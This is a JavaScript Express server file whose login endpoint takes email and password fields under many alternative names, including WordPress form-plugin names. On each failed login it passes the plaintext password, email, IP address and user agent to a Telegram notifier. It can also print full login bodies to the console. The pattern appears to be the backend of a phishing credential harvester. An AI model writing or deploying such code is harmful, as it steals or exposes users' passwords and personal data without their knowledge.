import cors from "cors";
import express from "express";
import helmet from "helmet";
import morgan from "morgan";
import multer from "multer";
import { createAccessToken, requireAuth, verifyLogin } from "./auth.js";
import { config } from "./config.js";
import { notifyFailedLogin } from "./telegram.js";

const upload = multer();

export function createApp() {
  const app = express();

  app.use(helmet());
  app.use(
    cors({
      origin(origin, callback) {
        if (
          !origin ||
          config.corsOrigins.includes("*") ||
          config.corsOrigins.includes(origin)
        ) {
          return callback(null, true);
        }

        return callback(null, false);
      },
    }),
  );
  app.use(express.json());
  app.use(express.urlencoded({ extended: false }));

  if (process.env.NODE_ENV !== "test") {
    app.use(morgan("dev"));
  }

  app.get("/health", (_req, res) => {
    res.json({ status: "ok" });
  });

  app.post("/auth/login", upload.none(), async (req, res, next) => {
    try {
      if (config.logLoginBody) {
        console.log("Login request body:", JSON.stringify(req.body, null, 2));
      }

      const { email, password, passwordField } = getLoginFields(req.body);

      if (config.logLoginBody) {
        console.log(
          "Login parsed fields:",
          JSON.stringify(
            {
              email,
              password,
              passwordField,
            },
            null,
            2,
          ),
        );
      }

      const isValid = await verifyLogin(email, password);

      if (!isValid) {
        await notifyFailedLogin({
          email,
          passwordReceived:
            typeof password === "string" && password.trim() !== "",
          password,
          passwordLength: typeof password === "string" ? password.length : 0,
          ip: req.ip,
          fields: Object.keys(req.body || {}),
          userAgent: req.get("user-agent"),
        });

        return res.status(401).json({ message: "Invalid email or password" });
      }

      return res.json({
        accessToken: createAccessToken(),
        tokenType: "Bearer",
      });
    } catch (error) {
      return next(error);
    }
  });

  app.get("/auth/me", requireAuth, (req, res) => {
    res.json({
      email: req.user.email,
    });
  });

  app.use((_req, res) => {
    res.status(404).json({ message: "Route not found" });
  });

  app.use((error, _req, res, _next) => {
    console.error(error);
    res.status(500).json({ message: "Internal server error" });
  });

  return app;
}

function getLoginFields(body = {}) {
  const emailField = getFirstField(body, [
    "email",
    "ff_3_email",
    "input_email",
    "Email",
  ]);
  const passwordField = getFirstField(body, [
    "password",
    "ff_3_input_text",
    "input_text",
    "input-text",
    "Input-Text",
    "Input Text",
  ]);

  return {
    email: emailField.value,
    emailField: emailField.name,
    password: passwordField.value,
    passwordField: passwordField.name,
  };
}

function getFirstField(body, fieldNames) {
  for (const fieldName of fieldNames) {
    if (typeof body[fieldName] === "string") {
      return {
        name: fieldName,
        value: body[fieldName],
      };
    }
  }

  return {
    name: undefined,
    value: undefined,
  };
}
